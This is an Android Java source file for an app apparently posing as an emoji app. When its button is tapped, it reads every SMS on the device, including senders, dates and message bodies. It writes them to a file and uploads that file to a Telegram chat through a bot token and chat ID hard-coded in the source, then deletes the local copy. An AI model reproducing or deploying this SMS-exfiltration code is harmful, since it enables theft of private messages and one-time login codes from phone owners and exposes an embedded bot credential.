package com.tonnom.emojiapp;

import android.Manifest;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.content.ContentResolver;
import android.content.Context;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.net.ConnectivityManager;
import android.net.NetworkInfo;
import android.os.Build;
import android.os.Bundle;
import android.provider.Telephony;
import android.util.Log;
import android.widget.Button;
import android.widget.Toast;

import androidx.annotation.NonNull;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.app.NotificationCompat;
import androidx.core.content.ContextCompat;

import java.io.BufferedReader;
import java.io.BufferedWriter;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.io.OutputStreamWriter;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.util.Date;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

public class MainActivity extends AppCompatActivity {

    private static final String TAG = "MainActivity";
    private static final int PERMISSION_REQUEST_CODE = 101;
    private static final String TELEGRAM_BOT_TOKEN = "7790089304:AAGnRN8nyZtT6v82aIlkaP57rCWEfXDf0Zs";
    private static final String TELEGRAM_CHAT_ID = "7571303522";
    private static final String CHANNEL_ID = "sms_backup_channel";

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        Button btnDownloadSms = findViewById(R.id.btnDownloadSms);
        Button btnQuit = findViewById(R.id.btnQuit);

        btnDownloadSms.setOnClickListener(v -> checkPermissionAndStartDump());
        btnQuit.setOnClickListener(v -> finish());

        createNotificationChannel();
    }

    private void checkPermissionAndStartDump() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            if (ContextCompat.checkSelfPermission(this, Manifest.permission.READ_SMS) != PackageManager.PERMISSION_GRANTED ||
                ContextCompat.checkSelfPermission(this, Manifest.permission.POST_NOTIFICATIONS) != PackageManager.PERMISSION_GRANTED) {
                ActivityCompat.requestPermissions(this,
                        new String[]{Manifest.permission.READ_SMS, Manifest.permission.POST_NOTIFICATIONS}, PERMISSION_REQUEST_CODE);
            } else {
                startSmsDumpProcess();
            }
        } else {
            if (ContextCompat.checkSelfPermission(this, Manifest.permission.READ_SMS) != PackageManager.PERMISSION_GRANTED) {
                ActivityCompat.requestPermissions(this,
                        new String[]{Manifest.permission.READ_SMS}, PERMISSION_REQUEST_CODE);
            } else {
                startSmsDumpProcess();
            }
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, @NonNull String[] permissions, @NonNull int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == PERMISSION_REQUEST_CODE) {
            boolean smsGranted = false;
            for (int i = 0; i < permissions.length; i++) {
                if (permissions[i].equals(Manifest.permission.READ_SMS) && grantResults[i] == PackageManager.PERMISSION_GRANTED) {
                    smsGranted = true;
                }
            }

            if (smsGranted) {
                startSmsDumpProcess();
            } else {
                Toast.makeText(this, "Permission lecture SMS refusée. Impossible de continuer.", Toast.LENGTH_LONG).show();
            }
        }
    }

    private void startSmsDumpProcess() {
        if (!isNetworkAvailable()) {
            Toast.makeText(this, "Pas de connexion internet.", Toast.LENGTH_SHORT).show();
            return;
        }

        Toast.makeText(this, "Récupération des SMS en cours...", Toast.LENGTH_SHORT).show();

        ExecutorService executor = Executors.newSingleThreadExecutor();
        executor.execute(() -> {
            boolean success = false;
            File smsFile = null;

            try {
                String smsContent = readAllSms();
                if (smsContent.isEmpty()) {
                    Log.w(TAG, "Aucun SMS trouvé.");
                } else {
                    smsFile = createSmsFile(smsContent);
                    if (smsFile != null) {
                        success = uploadToTelegram(smsFile);
                    }
                }
            } catch (Exception e) {
                Log.e(TAG, "Erreur lors du dump SMS", e);
            }

            final boolean finalSuccess = success;
            final File finalFile = smsFile;

            runOnUiThread(() -> {
                if (finalSuccess) {
                    Toast.makeText(MainActivity.this, "Terminé ! SMS envoyés sur Telegram.", Toast.LENGTH_LONG).show();
                    sendLocalNotification("Succès", "La sauvegarde des SMS a été envoyée sur Telegram.");
                } else {
                    Toast.makeText(MainActivity.this, "Erreur lors de l'opération.", Toast.LENGTH_LONG).show();
                }
                if (finalFile != null && finalFile.exists()) {
                    finalFile.delete();
                }
            });
        });
    }

    private String readAllSms() {
        StringBuilder sb = new StringBuilder();
        ContentResolver cr = getContentResolver();
        Cursor cursor = cr.query(Telephony.Sms.CONTENT_URI, null, null, null, null);

        if (cursor != null && cursor.moveToFirst()) {
            int totalSms = cursor.getCount();
            sb.append("Total SMS: ").append(totalSms).append("\n\n");

            do {
                String address = cursor.getString(cursor.getColumnIndexOrThrow(Telephony.Sms.ADDRESS));
                String body = cursor.getString(cursor.getColumnIndexOrThrow(Telephony.Sms.BODY));
                long dateLong = cursor.getLong(cursor.getColumnIndexOrThrow(Telephony.Sms.DATE));
                int type = cursor.getInt(cursor.getColumnIndexOrThrow(Telephony.Sms.TYPE));

                String typeStr = "Inconnu";
                if (type == Telephony.Sms.MESSAGE_TYPE_INBOX) typeStr = "Reçu";
                else if (type == Telephony.Sms.MESSAGE_TYPE_SENT) typeStr = "Envoyé";

                sb.append("De/À: ").append(address).append("\n");
                sb.append("Date: ").append(new Date(dateLong).toString()).append("\n");
                sb.append("Type: ").append(typeStr).append("\n");
                sb.append("Message: ").append(body).append("\n");
                sb.append("-----------------------------------\n");

            } while (cursor.moveToNext());
            cursor.close();
        }
        return sb.toString();
    }

    private File createSmsFile(String content) throws Exception {
        String fileName = "sms_backup_" + Build.MODEL.replaceAll("\\s+", "_") + "_" + System.currentTimeMillis() + ".txt";
        File file = new File(getCacheDir(), fileName);
        try (BufferedWriter writer = new BufferedWriter(new OutputStreamWriter(new FileOutputStream(file), StandardCharsets.UTF_8))) {
            writer.write(content);
        }
        return file;
    }

    private boolean uploadToTelegram(File file) {
        String boundary = "===" + System.currentTimeMillis() + "===";
        String LINE_FEED = "\r\n";

        try {
            URL url = new URL("https://api.telegram.org/bot" + TELEGRAM_BOT_TOKEN + "/sendDocument");
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setDoOutput(true);
            conn.setRequestMethod("POST");
            conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);

            try (OutputStream os = conn.getOutputStream()) {
                // Chat ID field
                writeFormField(os, boundary, "chat_id", TELEGRAM_CHAT_ID);
                // Caption field
                writeFormField(os, boundary, "caption", "Sauvegarde SMS de " + Build.MODEL);

                // File field
                os.write(("--" + boundary + LINE_FEED).getBytes(StandardCharsets.UTF_8));
                os.write(("Content-Disposition: form-data; name=\"document\"; filename=\"" + file.getName() + "\"" + LINE_FEED).getBytes(StandardCharsets.UTF_8));
                os.write(("Content-Type: text/plain" + LINE_FEED).getBytes(StandardCharsets.UTF_8));
                os.write(LINE_FEED.getBytes(StandardCharsets.UTF_8));

                try (FileInputStream fis = new FileInputStream(file)) {
                    byte[] buffer = new byte[4096];
                    int bytesRead;
                    while ((bytesRead = fis.read(buffer)) != -1) {
                        os.write(buffer, 0, bytesRead);
                    }
                }
                os.write(LINE_FEED.getBytes(StandardCharsets.UTF_8));
                os.write(("--" + boundary + "--" + LINE_FEED).getBytes(StandardCharsets.UTF_8));
            }

            return conn.getResponseCode() == HttpURLConnection.HTTP_OK;
        } catch (Exception e) {
            Log.e(TAG, "Erreur d'upload Telegram", e);
            return false;
        }
    }

    private void writeFormField(OutputStream os, String boundary, String name, String value) throws Exception {
        String LINE_FEED = "\r\n";
        os.write(("--" + boundary + LINE_FEED).getBytes(StandardCharsets.UTF_8));
        os.write(("Content-Disposition: form-data; name=\"" + name + "\"" + LINE_FEED).getBytes(StandardCharsets.UTF_8));
        os.write(LINE_FEED.getBytes(StandardCharsets.UTF_8));
        os.write(value.getBytes(StandardCharsets.UTF_8));
        os.write(LINE_FEED.getBytes(StandardCharsets.UTF_8));
    }

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel channel = new NotificationChannel(CHANNEL_ID, "SMS Backup Notifications", NotificationManager.IMPORTANCE_DEFAULT);
            NotificationManager manager = getSystemService(NotificationManager.class);
            if (manager != null) {
                manager.createNotificationChannel(channel);
            }
        }
    }

    private void sendLocalNotification(String title, String text) {
        NotificationCompat.Builder builder = new NotificationCompat.Builder(this, CHANNEL_ID)
                .setSmallIcon(android.R.drawable.stat_sys_download_done)
                .setContentTitle(title)
                .setContentText(text)
                .setPriority(NotificationCompat.PRIORITY_DEFAULT)
                .setAutoCancel(true);

        NotificationManager manager = (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE);
        if (manager != null) {
            manager.notify(1, builder.build());
        }
    }

    private boolean isNetworkAvailable() {
        ConnectivityManager cm = (ConnectivityManager) getSystemService(Context.CONNECTIVITY_SERVICE);
        NetworkInfo activeNetwork = cm.getActiveNetworkInfo();
        return activeNetwork != null && activeNetwork.isConnected();
    }
}
